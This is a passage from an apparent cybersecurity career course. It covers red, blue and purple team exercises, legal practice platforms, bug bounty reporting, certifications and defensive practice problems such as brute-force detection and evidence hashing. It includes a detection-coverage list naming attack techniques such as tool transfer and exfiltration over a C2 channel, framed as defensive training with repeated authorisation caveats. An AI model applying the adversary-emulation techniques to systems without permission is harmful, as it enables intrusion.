- Video: [ASLR, Stack Canaries and NX: How Modern Systems Stop Buffer Overflows (Security Zines)](https://www.youtube.com/watch?v=bLPmUpdlFYg) · the mitigations explained
:::

### Red team, blue team and purple team exercises

::: plain
A football team practises by playing against its own reserves. The reserves attack the way the next opponent might, the first team defends, and afterwards the coach stops the game and says, "Here is where they got through and why." Security teams do the same. The red team plays the attacker, the blue team defends and detects, and in a purple exercise both sit at the same table and learn from each move while it happens.
:::

**The colours.**

| Team | Job | Measures success by |
|---|---|---|
| **Red** | Emulate a realistic adversary against agreed targets, quietly, to test people, process and technology together | Reaching the agreed objective, and what the defenders noticed |
| **Blue** | Detect, investigate and respond; harden systems | Detection and response times, coverage |
| **Purple** | A collaboration, not a separate team: red and blue run techniques step by step and tune detections together | Detections added and verified |
| **White** | Referees: sets rules, safety limits and the scoreboard | Safe, useful exercise |

**Red team versus pentest.** A pentest looks for as many weaknesses as possible in a scope. A red team engagement picks an objective ("read the customer database") and a threat profile, and tests whether the organisation notices. Defenders may not know it is happening (with a small trusted group aware), which tests the real response. Because of that it needs strong authorisation, a safe "stop" mechanism and legal review.

**Adversary emulation and ATT&CK.** Instead of guessing what attackers do, teams take a real group's known behaviour as documented in MITRE ATT&CK and reproduce each technique in a controlled way. Public resources include the Center for Threat-Informed Defense's Adversary Emulation Library (plans for specific groups), Atomic Red Team (small, technique-by-technique tests mapped to ATT&CK ids, designed to be run on systems you own to check your own detections) and MITRE Caldera (an automation framework). I have not run any of them here. The safe-use rule is the same for each: only your own lab or systems with written approval, and nothing that is destructive.

**The purple loop.** Choose a technique, run a harmless emulation of it, check whether a log was produced and whether a detection fired, and if not, write or tune the rule, then run it again to prove it works.

[[fig:secops_purple]]

**A loop you can run.** `coverage.py` (run) lists seven ATT&CK techniques that the planted attack story in the synthetic logs represents, and checks which were caught by the tuned rule set from the SIEM topic. The technique ids and names come from the ATT&CK site:

```text
== before the exercise: 4 rules ==
  detected  T1110 Brute Force
  MISSED    T1078 Valid Accounts
  MISSED    T1033 System Owner/User Discovery
  detected  T1105 Ingress Tool Transfer
  detected  T1053.003 Scheduled Task/Job: Cron
  MISSED    T1071.004 App Layer Protocol: DNS
  detected  T1041 Exfiltration Over C2 Channel
  coverage 4/7
```

The exercise found three gaps. Two new rules, one for the known-bad DNS name and one for `whoami` run by a service user, were added, and the emulation was replayed:

```text
== after the exercise: 6 rules ==
  detected  T1110 Brute Force
  MISSED    T1078 Valid Accounts
  detected  T1033 System Owner/User Discovery
  detected  T1105 Ingress Tool Transfer
  detected  T1053.003 Scheduled Task/Job: Cron
  detected  T1071.004 App Layer Protocol: DNS
  detected  T1041 Exfiltration Over C2 Channel
  coverage 6/7
```

Coverage rose from 4 of 7 to 6 of 7. The remaining gap, valid accounts, needs the sequence rule from the SIEM topic (a success after many failures), which is a correlation and not a single-event rule. The lesson is in the numbers as much as the mechanism: detection coverage is something you can measure and improve in small steps. Be honest about the limits, too. Two of the new rules are weak: a rule that alerts whenever `whoami` runs will be noisy in a real estate, and a domain rule only catches that one domain. I added them to show the loop, not as good production rules.

**Tabletop exercises.** A tabletop is a discussion, with no systems touched. A facilitator reads a scenario ("at 09:10 the help desk reports that the finance share is encrypted"), adds an inject every few minutes (a journalist calls; a regulator emails), and the team says what they would do and who decides. It tests the decision chain, the contact list and the communication plan, at almost no cost. Record the gaps as actions with owners.

**Running a good exercise.** State objectives first ("validate detections for credential theft"). Agree the scope and safety limits (no production outages; a stop word). Use the ATT&CK matrix to plan and to report. Capture evidence for each step: did the log exist, did the rule fire, how long until someone looked. End with a short, shared report, and repeat the loop until the gaps close.

> **Pitfall:** Treating the exercise as a contest. If red "wins" and blue is embarrassed, people stop sharing, and the value (learning) is lost. Agree that every miss is a finding about the system.

> **Tip:** Track three numbers across exercises: the share of techniques with a log source, the share with a working detection, and the time from technique to alert. They show progress more honestly than a count of rules.

::: deeper
**Assumed breach.** Many exercises start with the attacker already holding a foothold (a stolen laptop or a user account). It skips the noisy entry phase and tests what matters most: detection and containment after the fact.

**Breach and attack simulation (BAS).** Commercial and open tools run a library of safe attack simulations continuously against your controls. They answer "did the control work today?" but do not replace human creativity.

**Ethics and safety.** Emulation code for real products can be misused. Keep emulation content in an access-controlled repository, run it only in approved scopes, and prefer benign stand-ins (a harmless marker file, a test string) that trigger the same telemetry without real damage.

**Detection engineering link.** A purple session ends with merged rules, each with a test. If the test for a rule is the emulation step itself, you have a regression suite for your detections.

> **Interview:** "What is purple teaming?" A collaborative exercise where attackers and defenders work together: the red side performs a technique, the blue side checks whether it was logged and detected, and they tune the detection immediately. The output is measurable coverage improvement rather than a secret win.

> **Interview:** "What is the difference between a red team and a pentest?" A pentest seeks breadth of vulnerabilities in a defined scope and is usually announced to the defenders. A red team pursues an objective with a realistic threat profile, often without the defenders' knowledge, to test detection and response as well as prevention.
:::

::: check
?? What does the white team do?
It referees the exercise: sets the rules and safety limits, handles deconfliction, and keeps the scoreboard or report.

?? In the `coverage.py` run, why is the valid-accounts technique still missed after the exercise?
A successful login by a legitimate account looks normal as a single event. Detecting it needs a correlation rule, such as a success shortly after many failures from the same source.

?? Why run a technique again after writing a new rule?
To prove the rule actually fires on the emulated behaviour and to keep the test as a regression check.
:::

::: resources
- Repo: [MITRE Center for Threat-Informed Defense: Adversary Emulation Library](https://github.com/center-for-threat-informed-defense/adversary_emulation_library) · emulation plans for named groups
- Repo: [Atomic Red Team](https://github.com/redcanaryco/atomic-red-team) · small tests mapped to ATT&CK, for checking your detections on your own systems
- Article: [MITRE ATT&CK resources](https://attack.mitre.org/resources/) · getting started guides and the matrices, free
- Repo: [Purple Team Exercise Framework](https://github.com/scythe-io/purple-team-exercise-framework) · a structured way to plan and run exercises
- Docs: [CISA tabletop exercise packages](https://www.cisa.gov/resources-tools/services/cisa-tabletop-exercise-packages) · scenarios and facilitator guides
- Video: [Red vs Blue vs Purple Team Explained for Beginners](https://www.youtube.com/watch?v=qFp1h9Etldo) · LabCyber, the team colours and what each does day to day
- Video: [How to Actually Use MITRE ATT&CK as a Beginner](https://www.youtube.com/watch?v=8Q6fts0KJ4o) · MyDFIR, practical use rather than memorising
:::

### Free places to practise: OverTheWire, picoCTF, TryHackMe, Hack The Box and PortSwigger Academy

::: plain
Nobody learns to swim by reading about water, and nobody learns security by reading either. The good news is that there are free, legal, purpose-built "pools": games and labs where the systems are meant to be attacked and every step is allowed. You practise inside the pool, and outside it you never touch anything that is not yours.
:::

**The rule that makes it legal.** Attack only (a) machines on your own computer or network, (b) targets that a training platform provides for exactly that purpose, and (c) systems where the owner has given written permission. A platform's rules define what "its" targets are: stay on the machines in your lab or challenge and do not attack the platform's other users or infrastructure. Many platforms also ask you not to publish solutions to active challenges, so read each one's terms before writing a blog post.

**A learning ladder.** Go up in order; one or two weeks on each rung is plenty to start.

| Step | Platform | What you learn | Notes |
|---|---|---|---|
| 1. Command line and Linux | **OverTheWire: Bandit** | Shell, SSH, permissions, pipes | Free, text only, very friendly |
| 2. Puzzles and the CTF mindset | **picoCTF** | Encodings, basic web, forensics, crypto and binary puzzles | Free and aimed at learners (run by Carnegie Mellon) |
| 3. Guided rooms | **TryHackMe** | Networking, Linux, web, SOC and blue-team paths, with in-browser machines | Free rooms plus a paid subscription for more |
| 4. Web application attacks | **PortSwigger Web Security Academy** | Injection, access control, XSS, request forgery, each with labs | Free; written by the makers of Burp Suite |
| 5. Realistic machines | **Hack The Box** (and its Academy) | Enumeration, exploitation, privilege escalation on full machines | Free tier; more with a subscription |
| 6. Blue-team practice | **CyberDefenders**, **LetsDefend** | Log and memory analysis, alert triage | Free and paid content |
| 7. Self-hosted targets | **OWASP Juice Shop**, **DVWA** | A vulnerable web shop and app in your own Docker | Free, on your machine |
| 8. Competitions | **CTFtime** listings | Team CTFs and write-ups to learn from | Free |

**Start with Bandit.** Its first level tells you to connect with SSH to a host, on a non-standard port, with a published password. The command from the OverTheWire page is `ssh bandit0@bandit.labs.overthewire.org -p 2220` (not run here: it connects to OverTheWire's own game server, which exists for this, but I did not need the session for this guide).

**What a beginner CTF puzzle looks like.** Many early challenges are about recognising an encoding and undoing it. This is my own puzzle, solved in `warmup.py` (run): a flag, rotated by 13 letters, then Base64-encoded.

```text
challenge text: c3ludHtlcm5xX2d1cl91dmFnX3N2ZWZnfQ==
after base64  : synt{ernq_gur_uvag_svefg}
after rot13   : flag{read_the_hint_first}
```

The clues are the look of the text: letters, digits and `=` at the end suggest Base64; the decoded text looks like a flag with shifted letters (`synt{` is `flag{` rotated by 13), which is ROT13. The habit to build is to identify, try, and write down what worked.

**Your own vulnerable lab.** OWASP Juice Shop is an intentionally vulnerable web shop; DVWA is a deliberately weak PHP app. With Docker, Juice Shop runs with `docker run --rm -p 127.0.0.1:3000:3000 bkimminich/juice-shop` (not run here; I did not pull any images for this section). Binding to `127.0.0.1` keeps it reachable only from your machine. Do not expose vulnerable apps to the internet.

**Habits that make the practice count.**

- Keep a notebook: for each challenge write the goal, what you tried, what worked, and the one-line lesson.
- Map each challenge to a weakness class (OWASP Top 10, CWE) and ask how a defender would have prevented or detected it.
- Try the defensive side too: for each attack you learn, find the log line it creates and write a detection rule.
- Read other people's write-ups after your own attempt, not before.
- Limit hints: struggle for a fixed time, then look.

> **Pitfall:** Running tools you do not understand against targets outside the platform. Scanners and exploit frameworks aimed at the wrong address are how learners end up in trouble. Check the target address twice.

> **Tip:** Spend one evening in the week on blue-team content (log analysis, alert triage). You work in data: these paths use the skills you already have.

::: deeper
**Why CTFs do not equal jobs.** Capture the flag competitions reward puzzle-solving speed; real work rewards reporting, patience and communication. Use CTFs for skills and the portfolio topic for proof.

**Hardware and VMs.** Most platforms provide a browser-based machine or a VPN to an isolated network. If you use a VPN to connect, treat the lab network as hostile and keep your real data off that machine or VM.

**Pwn and reverse engineering.** pwn.college (Arizona State University) offers free, structured, sandboxed modules on memory corruption, reverse engineering and more. It fits after the previous topic, provided you stay on its own challenge systems.

**Scoreboards and etiquette.** Do not share flags, and do not attack other players. Many platforms ban accounts that do.

> **Interview:** "How do you keep your skills current?" Regular practice on legal platforms (name two), write-ups of what I learned, a home lab with a SIEM or Juice Shop, following advisories and breach reports, and turning what I learn into detections or hardening for my own systems.

> **Interview:** "What would you not do when practising?" Never point tools at systems without permission, never reuse techniques on production, and never share solutions against a platform's rules.
:::

::: check
?? What makes practising on Juice Shop legal, while scanning a random website is not?
You own and run the Juice Shop instance, so you have the owner's permission. The random website's owner has not given it.

?? In the warm-up puzzle, what clues suggested Base64 and then ROT13?
Base64 looks like letters and digits with `=` padding at the end. After decoding, text shaped like `xxxx{...}` with the wrong letters suggests a rotation cipher, and `synt` rotated by 13 gives `flag`.

?? Why keep a notebook of challenges?
It turns scattered puzzles into reviewable knowledge, and a tidy set of lessons is also raw material for a portfolio.
:::

::: resources
- Lab: [OverTheWire: Bandit](https://overthewire.org/wargames/bandit/) · a free game that teaches SSH and Linux by playing it
- Lab: [TryHackMe](https://tryhackme.com/) · guided rooms for beginners, including SOC and OWASP paths
- Course: [PortSwigger Web Security Academy](https://portswigger.net/web-security) · free web-attack labs with clear explanations
- Lab: [OWASP Juice Shop](https://owasp.org/www-project-juice-shop/) · the intentionally vulnerable shop you can run locally
- Article: [CTFtime: what is a CTF?](https://ctftime.org/ctf-wtf/) · formats of capture the flag competitions
- Video: [OverTheWire Bandit Walkthrough, Levels 0 to 6 (HackerSploit)](https://www.youtube.com/watch?v=ff2Au8BIy_A) · the first levels step by step
- Video: [BEGINNER Capture The Flag, PicoCTF 2021 "Obedient Cat" (John Hammond)](https://www.youtube.com/watch?v=P07NH5F-t3s) · what a first CTF challenge feels like
:::

### Bug bounties and a security portfolio

::: plain
Some companies say to the world: "If you find a hole in our fence and tell us privately, we will thank you, and maybe pay you." That standing offer is a bug bounty programme. It is like being paid a reward for finding a lost wallet, but with strict rules about how you may look and what you must not do while looking. Done well, it also becomes your public proof that you can find and explain real problems.
:::

**How programmes work.** A company (or a platform such as HackerOne, Bugcrowd, Intigriti or YesWeHack on its behalf, or the company itself, as with Google's own programme) publishes a **policy** that says what is in scope, what is not, which kinds of bugs qualify and what is forbidden. You test only the in-scope assets, report a finding privately, and the team triages it: valid, duplicate (someone else reported first), informational or out of scope. Valid findings earn money, recognition or both. A **vulnerability disclosure policy (VDP)** is the same without payment: a promise not to take legal action and a way to report.

**Read a programme like a contract.** Before you test, read every line:

| Section | What to look for |
|---|---|
| **Scope** | Exact domains and apps; wildcard scope; mobile apps; APIs |
| **Out of scope** | Third-party services, staff, physical, denial of service, automated scanners above a rate |
| **Rules** | Test accounts only, no access to other users' data beyond proof, rate limits, no social engineering |
| **Safe harbour** | A statement that good-faith research will not be pursued; the wording matters |
| **Rewards and severity** | How severity is judged, payout table, whether duplicates pay |
| **Response times** | How quickly triage happens, disclosure rules |

**Finding a way to report.** Most sites should publish a `security.txt` file (RFC 9116) at `/.well-known/security.txt`, saying how to contact their security team. I fetched one from a large company's public site with `curl -s https://www.cloudflare.com/.well-known/security.txt` (a single read of a public file, as the RFC intends). The start of the answer:

```text
Contact: https://hackerone.com/cloudflare
# All abuse reports should be submitted to our Trust & Safety team through
# our dedicated page.
Contact: https://www.cloudflare.com/abuse/

Policy: https://www.cloudflare.com/disclosure/
Hiring: https://www.cloudflare.com/careers/jobs/

Preferred-Languages: en
Canonical: https://www.cloudflare.com/.well-known/security.txt
```

The `Contact` and `Policy` lines tell a researcher where to go and what rules apply. Add one to your own sites.

**Writing a report that gets paid.** Triagers read many reports. Make yours easy: a clear title; the affected asset; a short summary; **numbered reproduction steps** that a stranger can follow; the **impact** in business terms (what an attacker gains); evidence (requests, screenshots); and a suggested fix. Be specific, calm and accurate: do not overstate severity, and do not include data you should not have. The toy `report_lint.py` (run) checks a draft report for these basics. The draft below is for my own practice app on `localhost`, and is intentionally weak:

```text
- missing section: Suggested fix
- vague wording: 'might'
- vague wording: 'could possibly'
- only 2 numbered reproduction step(s): a stranger must be able to follow them
```

Each line is a reason a triager might bounce the report. Never test a real target to "practise" reporting: use your own app or a training platform.

**What to expect.** Bounty hunting is competitive and uneven: popular programmes have many hunters and many duplicates, and most beginners earn little at first. It is a good way to practise web testing on real systems within safe limits, not a reliable income. Start with a few programmes whose scope and documentation are clear, concentrate on one vulnerability class at a time, and learn from the disclosed reports in the platforms' public lists.

**A portfolio that shows skill.** Hiring managers want evidence that you can do and explain the work:

- **Write-ups** of labs and CTFs you completed (respect platform rules), with what you learned and how a defender would detect or prevent it.
- **Detection content**: a small repository of Sigma rules with tests, ATT&CK mappings and notes on false positives.
- **Tools and scripts** you wrote, such as log parsers, alert-tuning helpers or the toy programs in this section rebuilt your own way.
- **A home lab** diagram and description (your own machines, a SIEM, a vulnerable app in an isolated network).
- **Disclosed findings** and thanks, if you have them, described in a way the affected company allows.
- A short, plain profile page with links. Do not publish personal data, real addresses of targets, or anything under a non-disclosure agreement.

> **Pitfall:** Testing outside scope "because it is the same company". Scope is a list of assets; a neighbouring subdomain may belong to another party. Out of scope means stop.

> **Tip:** Your data-engineering background is an advantage. Pipelines, logs and cloud storage misconfigurations (public buckets, leaky dashboards) are real bug classes, and detection engineering and security data work are in demand.

::: deeper
**Coordinated disclosure.** The common norm is to give the vendor reasonable time (often 90 days) to fix a flaw before publishing details, with agreement on timelines. The CERT/CC guide linked below describes the process for reporters and vendors. Never sell or trade vulnerabilities on the side.

**CVE and CNAs.** Vulnerabilities in widely used software receive CVE ids from CVE Numbering Authorities (CNAs): vendors, some platforms and CERTs. If you find one in an open-source project, follow its security policy; the maintainers or a CNA will coordinate an id.

**Legal risk.** Safe-harbour language protects you only inside its limits and only against the company, not against other laws or third parties. If a policy is unclear, ask before testing. Do not access, modify or keep other people's data beyond what proves the issue.

**Ethics.** Report what you find even when it is minor, do not demand payment under threat, and never publish details before the fix unless the agreed policy allows.

> **Interview:** "You find customer data exposed on a company's public website. What do you do?" Stop accessing it, record minimal evidence, look for `security.txt` or a disclosure programme, report privately with clear steps, do not download more data or share it, and allow the company time to fix before any disclosure.

> **Interview:** "What makes a good vulnerability report?" A specific title, affected asset, reproducible numbered steps, evidence, a realistic impact statement and a suggested fix, written so that an engineer who has never seen the issue can confirm it quickly.
:::

::: check
?? What is the difference between a bug bounty programme and a VDP?
A bounty programme pays for valid findings within its scope. A VDP only provides a way to report and a promise of good-faith handling, usually without payment.

?? Where do you look first to find out how to report a flaw on a company's website?
The `/.well-known/security.txt` file (RFC 9116) and the company's security or disclosure policy page.

?? Why is "out of scope" an important phrase in a programme policy?
Testing assets not listed as in scope has no safe-harbour protection, may affect third parties, and can be illegal.
:::

::: resources
- Spec: [RFC 9116: A File Format to Aid in Security Vulnerability Disclosure](https://www.rfc-editor.org/rfc/rfc9116) · the `security.txt` format
- Course: [Hacker101](https://www.hacker101.com/) · free web security classes from HackerOne
- Docs: [CERT Guide to Coordinated Vulnerability Disclosure](https://certcc.github.io/CERT-Guide-to-CVD/) · the process for reporters and vendors
- Docs: [disclose.io](https://disclose.io/) · standard safe-harbour wording and policy templates
- Blog: [Intigriti blog](https://blog.intigriti.com/) · researcher-facing articles on finding and reporting bugs
- Video: [How to Become a Top Bug Bounty Hunter (NahamSec)](https://www.youtube.com/watch?v=oFxcG7yerG4) · a well-known hunter on how to start
- Video: [The No BS Bug Bounty and Web Hacking Roadmap (NahamSec)](https://www.youtube.com/watch?v=AMQq06WUMVk) · a sensible order to learn things
:::

### Security certifications and a 12-month plan

::: plain
A certificate is like a driving licence: it does not prove you are a great driver, but it tells an employer you passed a test and learned the rules. It helps most at the start of a career and for getting past automated CV filters. What finally gets you hired is evidence that you can do the work, so the best plan mixes a few well-chosen certificates with hands-on projects.
:::

**What each certificate proves.** Exam details, prices and names change, so treat this as a guide and check the vendor page before you commit.

| Certificate | Area and level | What it proves | Honest note |
|---|---|---|---|
| **CompTIA Security+** | Entry, vendor-neutral | Broad security vocabulary and concepts, including some practical questions | The most common first certificate and often required for government-linked roles; breadth, not depth |
| **CompTIA Network+** or **Cisco CCNA** | Networking | How networks work and are configured | You have covered much of this in the earlier sections; CCNA is deeper and Cisco-flavoured |
| **CompTIA CySA+** | Intermediate, analyst | Log analysis, threat detection and response | A good match for the detection and response topics here |
| **CompTIA PenTest+** | Intermediate, offensive | Planning and reporting a test, plus tooling | Less recognised than OSCP among offensive hiring managers |
| **OffSec OSCP** (PEN-200) | Advanced, offensive | A long hands-on exam that ends in a written report | Respected for practical skill, demanding and expensive; only useful if you want offensive work |
| **Google Cloud Professional Cloud Security Engineer** | Cloud security | Designing and running security on Google Cloud | A strong fit for your background, and cloud skills are in demand |
| **AWS Certified Security - Specialty** | Cloud security | The same for AWS | Valuable if your employer uses AWS |
| **ISC2 CISSP** | Management, experienced | Breadth across security management | Needs several years of relevant experience to be fully awarded; leans towards management |
| **GIAC (SANS) certificates** | Specialist, strong reputation | Deep skill in a topic (for example forensics or detection) | Very high cost for the training that comes with it; often paid by employers |

Costs range widely: Google listed its professional-level exams at US$200 on the page I checked, whereas OffSec's PEN-200 course and exam bundles, shown on its page, were priced in the thousands of dollars. Prices and versions change, so read the current exam guide before you study. Always study from the **official exam objectives**: they are free and define what is asked.

**Value, honestly.** Certificates can get an interview, and some employers require them. They do not replace experience, and collecting many of them without projects looks like box-ticking. For a data engineer, a cloud security certificate plus a visible detection-engineering portfolio is usually worth more than an entry-level generalist certificate followed by nothing. Ask the employers you like what they value, and check job adverts for the titles you want.

**A 12-month plan.** Around 7 hours a week, adjusted to your life. The script `plan_hours.py` (run) adds the hours up:

```text
Months 1-3: foundations                       13 weeks x 7 h =  91 h
Months 4-6: web, cloud, analyst skills        13 weeks x 7 h =  91 h
Months 7-9: detection lab and certificate     13 weeks x 7 h =  91 h
Months 10-12: portfolio and job search        13 weeks x 6 h =  78 h
total                                         351 h  (about 6.8 h/week over the year)
```

| Months | Focus | Output by the end |
|---|---|---|
| 1 to 3 | This course's networking and security fundamentals; Bandit; first TryHackMe paths; read the Security+ objectives and fill gaps | Notebook of 20 challenges; a home lab with two containers; Security+ (or cloud fundamentals) booked |
| 4 to 6 | Web security on PortSwigger (injection, access control, XSS); cloud IAM and logging on Google Cloud; blue-team rooms | 25 completed labs with notes; an audit-log pipeline into BigQuery; one write-up published |
| 7 to 9 | A detection lab: collect logs into a SIEM you run yourself, write and test 10 Sigma-style rules mapped to ATT&CK, run a purple loop; sit the cloud security or analyst exam | Repository of rules with tests and a coverage map; one certificate passed |
| 10 to 12 | Portfolio polish, a small bug bounty or CTF season, interview practice with the Interview Q&A section, applications | Public portfolio page, 2 write-ups, 10 mock interview answers rehearsed, applications sent |

Build your lab with tools you own, on your own machine, and keep it isolated. Free SIEM options you could try (none installed here, so I show no commands) include Security Onion, Wazuh and the Elastic stack.

**Roles this leads to.** Security analyst (SOC), detection engineer, incident responder, cloud security engineer, vulnerability management, application security, and, for you, **security data engineer**: building the pipelines, schemas and analytics that the teams above depend on. The NICE framework lists work roles and the skills each needs.

> **Pitfall:** Paying for an expensive course before you know which path you want. Free content and a cheap entry exam teach you what you enjoy; buy depth after that.

> **Tip:** Schedule the exam before you feel ready. A date turns a vague plan into weekly targets. Choose a date with a few weeks of slack.

::: deeper
**Exam objectives as a syllabus.** Download the current objectives PDF, turn each bullet into a question, and mark it red, amber or green. Study red first. Objectives are revised periodically, so check the version that the exam will use.

**Experience requirements.** Some certificates (CISSP, for example) require documented years of experience or grant an associate status until you have them. Read the eligibility rules before buying.

**Vendor-neutral versus vendor-specific.** Neutral ones teach concepts; vendor ones teach a product you will use at work. The best combination for an employee is usually one of each.

**Renewal.** Most certificates expire unless renewed with fees or continuing education. Factor that cost into the decision.

**Interviews.** Hiring managers ask scenario questions, not exam trivia: "a user reports a strange login alert; what do you do?" Practise answering aloud with a timeline, reasoning and trade-offs.

> **Interview:** "Why do you want a security role, coming from data engineering?" Because security work is mostly data work: collecting, modelling and analysing logs at scale, building reliable pipelines, measuring detection quality. I bring pipeline and cloud skills and have added detection engineering, incident response and vulnerability management, shown in this portfolio.

> **Interview:** "Which certificate would you choose first and why?" Security+ for vocabulary if I had no prior security exposure; otherwise a cloud security certificate on the platform I use daily, because it proves applied skill in my own environment.
:::

::: check
?? What is the best source for what an exam will ask?
The official exam objectives or exam guide from the certifying body, which are free and list the topics and weight.

?? Why might a cloud security certificate suit you better than a generic one?
You already work with a cloud platform, so it shows applied, job-relevant skill, and cloud security roles are in demand.

?? What should the last quarter of a 12-month plan contain?
Portfolio polish, public write-ups, interview practice and applications, so that the learning is turned into evidence and opportunities.
:::

::: resources
- Docs: [CompTIA Security+](https://www.comptia.org/en-us/certifications/security/) · the official page and exam objectives
- Docs: [OffSec PEN-200 and OSCP](https://www.offsec.com/courses/pen-200/) · the practical penetration testing course and exam
- Docs: [Google Cloud Professional Cloud Security Engineer](https://cloud.google.com/learn/certification/cloud-security-engineer) · exam guide and sample questions
- Article: [SANS: cybersecurity careers](https://www.sans.org/cybersecurity-careers/) · career guidance from a training body (it also sells courses)
- Docs: [NICE Framework resource center](https://www.nist.gov/itl/applied-cybersecurity/nice/nice-framework-resource-center) · work roles and the skills each needs
- Video: [How I Would Learn Cyber Security If I Could Start Over (6 Month Plan), UnixGuy](https://www.youtube.com/watch?v=4gr5m1xz0Ds) · a career roadmap from a practitioner
- Video: [GRC vs SOC Analyst (UnixGuy)](https://www.youtube.com/watch?v=SWANR7EE0dk) · an honest comparison of two entry paths
:::

## Wrap-up

### Cheat sheet

| Task | What to remember |
|---|---|
| What to log | Authentication, admin actions, process activity, network and DNS, application events, data access; never secrets |
| Time | UTC everywhere, NTP on every host, RFC 3339 timestamps; correct known clock skew before merging |
| Log path | Source, agent, queue, processor, store; ship off the host fast; give events ids so duplicates can be removed |
| Rule shapes | Single match, threshold, sequence (correlation), baseline, indicator match |
| Rule quality | Precision (share of alerts that are real) and recall (share of attacks caught); test on normal data and on the attack |
| Sigma | YAML with `logsource`, `detection`, `condition`, `level`, ATT&CK `tags`; thresholds need a correlation rule |
| Alert fatigue | Capacity = analysts x triage minutes / minutes per alert; volume above capacity is blindness |
| IR lifecycle | NIST 800-61 Rev 2: prepare; detect and analyse; contain, eradicate, recover; post-incident. Rev 3 (April 2025) maps to CSF 2.0 |
| IR roles | Incident commander, operations lead, communications lead, scribe; one channel, one document |
| Severity | SEV1 to SEV4 by impact; each level sets who is paged and how often updates go out |
| Evidence | Most volatile first (memory, then disk, then logs); hash, make a copy, work on the copy, keep a chain of custody |
| Timeline | Merge sources in UTC, pivot on entities, mark which lines are assumption |
| Vulnerability priority | CVSS (severity) + EPSS (likelihood in 30 days) + KEV (exploited now) + exposure + asset value |
| Scanning rule | Only systems you own or have written permission to scan |
| IOCs | Carry source, confidence and expiry; defang when sharing; behaviours (TTPs) beat hashes |
| Pentest paperwork | Authorisation, scope, rules of engagement, reporting format, retest |
| Memory safety | Overflows corrupt neighbouring memory; canary, NX, ASLR, fortify raise the cost; memory-safe languages remove the class |
| Purple loop | Emulate a technique, check the log and the alert, write or tune the rule, replay |
| Practice | Bandit, picoCTF, TryHackMe, PortSwigger, Hack The Box, your own Juice Shop; stay inside the lab |
| Bug bounty | Read scope and safe harbour; `security.txt`; reproducible, calm reports |

### Practice

::: try
**1. Brute-force detector (typical interview task).** You receive failed-login events as `(timestamp_seconds, ip)` pairs sorted by time. Write `brute_force_sources(events, threshold=5, window=60)` that returns each address that made at least `threshold` failed attempts inside any `window`-second span, with the timestamp when it first crossed the threshold. Use the events `a` at 0, 10, 20, 30, 40 and `b` at 0, 30, 60, 90, 120 and explain the result.
:::

?? A solution to 1

```python
from collections import defaultdict, deque

def brute_force_sources(events, threshold=5, window=60):
    recent, flagged = defaultdict(deque), {}
    for ts, ip in events:
        q = recent[ip]
        q.append(ts)
        while q and q[0] <= ts - window:      # keep only the last `window` seconds
            q.popleft()
        if len(q) >= threshold and ip not in flagged:
            flagged[ip] = ts
    return flagged

events = [(0, "a"), (10, "a"), (20, "a"), (30, "a"), (40, "a"),
          (0, "b"), (30, "b"), (60, "b"), (90, "b"), (120, "b")]
events.sort()
print(brute_force_sources(events))
# Output:
# {'a': 40}
```

A sliding window (a deque per address) gives O(n) time overall, because each timestamp enters and leaves once. Address `b` makes five attempts but never five within 60 seconds, so it is not flagged; address `a` crosses the threshold at 40. Mention the design choices: the window edge (here a timestamp exactly `window` seconds old is dropped), memory growth for many addresses (expire idle keys), and that real rules also need an allow-list for known jobs.

::: try
**2. Prioritise three findings.** (a) A critical remote code execution flaw (CVSS 9.8) in a library used by an internal batch job, no known exploitation, EPSS 0.01. (b) A reflected XSS (CVSS 6.1) on the public login page, listed in the KEV catalogue. (c) A high-severity privilege escalation (CVSS 7.8) on a developer laptop, EPSS 0.02. Order them and justify each placement.
:::

?? Answer to 2
Order: (b), then (a), then (c). (b) is exposed to the internet, on a sensitive page, and already exploited in the wild (KEV): fix or mitigate within days, despite the lower CVSS. (a) is severe but internal and not being exploited: schedule promptly (for example 30 days), and add a compensating control if the job handles sensitive data. (c) needs local access and has low exploitation likelihood: use the normal patch cycle. The reasoning is CVSS for impact, EPSS and KEV for likelihood, and exposure and asset value for context, exactly as in the prioritisation script.

::: try
**3. Incident metrics.** Three incidents had (first malicious event, detected, recovered) times: 02:00, 02:10, 05:10; 14:00, 16:00, 20:00; 09:00, 09:05, 10:05 (each on a different day). Compute the mean time to detect, the mean time to recover (from detection) and the median time to detect. Which number would you show the board, and why?
:::

?? A solution to 3

```python
from datetime import datetime
f = datetime.fromisoformat
incidents = [("2026-03-01T02:00", "2026-03-01T02:10", "2026-03-01T05:10"),
             ("2026-03-08T14:00", "2026-03-08T16:00", "2026-03-08T20:00"),
             ("2026-03-20T09:00", "2026-03-20T09:05", "2026-03-20T10:05")]
mttd = sum((f(d) - f(s)).total_seconds() for s, d, r in incidents) / len(incidents) / 60
mttr = sum((f(r) - f(d)).total_seconds() for s, d, r in incidents) / len(incidents) / 60
print(f"mean time to detect {mttd:.0f} min, mean time to recover {mttr:.0f} min, median detect {sorted((f(d)-f(s)).total_seconds()/60 for s,d,r in incidents)[1]:.0f} min")
# Output:
# mean time to detect 45 min, mean time to recover 160 min, median detect 10 min
```

The mean detection time (45 minutes) is pulled up by one slow incident (two hours), while the median is 10 minutes. With three data points neither is reliable, so show the list and the outlier with the reason, and track them over time. A single average hides the incidents you most need to learn from.

::: try
**4. Evidence handling.** A laptop disk image `laptop.img` must be analysed. Write the shell commands (macOS or Linux) that record its hash, make it read-only, create a working copy, and prove afterwards that the original is unchanged. What else goes in the notes?
:::

?? A solution to 4

```bash
shasum -a 256 laptop.img | tee laptop.img.sha256    # record the hash first (on Linux: sha256sum)
chmod a-w laptop.img                                # the original is now read-only
cp laptop.img working.img && chmod u+w working.img  # work only on the copy
# ... analysis on working.img ...
shasum -a 256 -c laptop.img.sha256                  # expect: laptop.img: OK
```

This is the same pattern as `forensic.sh` earlier in the section (this snippet itself was not run, because there is no `laptop.img`). The notes should record who acquired the image, when (UTC), from which device (serial number kept in the private case file), the tool and its version, the hash, where the original is stored, and every person who handled it (chain of custody). Verify the copy's hash against the original before you start.

::: try
**5. Interview scenario: "an employee says they clicked a link in a phishing email and entered their password." What do you do?**
:::

?? Answer to 5
